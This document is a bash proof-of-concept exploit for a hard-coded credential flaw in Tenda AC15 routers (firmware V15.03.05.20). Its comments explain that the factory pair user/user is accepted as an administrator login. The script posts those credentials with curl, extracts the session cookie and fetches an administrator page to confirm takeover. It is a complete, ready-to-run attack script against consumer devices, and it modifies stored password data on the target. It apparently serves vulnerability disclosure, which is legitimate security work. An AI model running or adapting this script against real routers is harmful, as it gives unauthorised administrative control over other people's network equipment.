#!/bin/bash
# PoC for [CVE-TBD] Tenda AC15 V15.03.05.20 Weak Hard-coded Credentials (CWE-1393).
#
# The factory configuration of every AC15 contains the pair sys.baseusername=user /
# sys.baseuserpass=user. bin/httpd accepts that pair at /login/Auth in addition to the
# administrator account, in every firmware state, and no web page displays or changes it.
#
# One request is enough: the reply sets the firmware's password cookie and the client is then
# logged in as an administrator.
#
# Lab device only: the login also rewrites the stored sys.userpass with the MD5 of the stored
# digest; the owner's own password keeps working.
#
# Usage: poc.sh <router> [port] [path]
#   path  an administrator form to fetch after logging in (default /goform/GetRouterStatus)
# Requires: bash, curl.
set -u
HOST=${1:?usage: poc.sh <router> [port] [path]}
PORT=${2:-80}
PATH_=${3:-/goform/GetRouterStatus}
BASE="http://$HOST:$PORT"
HDR=$(mktemp)
BODY=$(mktemp)
trap 'rm -f "$HDR" "$BODY"' EXIT

echo "[*] target $BASE"
echo "[*] single POST /login/Auth with the factory pair user/user"
curl -s -o "$BODY" -D "$HDR" -m 15 \
    --data "username=user&password=user" "$BASE/login/Auth"
grep -i -E '^HTTP|^Location|^Set-Cookie' "$HDR" | tr -d '\r' | sed 's/^/    /'

CK=$(grep -i '^Set-Cookie' "$HDR" | tr -d '\r' | sed 's/^[Ss]et-[Cc]ookie: *//' | cut -d';' -f1 | head -1)
if [ -z "$CK" ]; then
    echo "[-] no session cookie: the device did not accept the pair (already fixed?)"
    exit 1
fi
echo "[+] session cookie: $CK"

echo "[*] fetching an administrator form with that cookie"
curl -s -o "$BODY" -m 15 -H "Cookie: $CK" "$BASE$PATH_"
if grep -q -i 'login-password' "$BODY"; then
    echo "[-] got the login page instead of administrator content"
    exit 1
fi
echo "[+] administrator content (first 120 bytes):"
head -c 120 "$BODY"; echo
echo
echo "[+] The factory pair is not shown anywhere in the web interface; it stays valid after the"
echo "    owner sets an administrator password, and it is identical on every unit of this model."
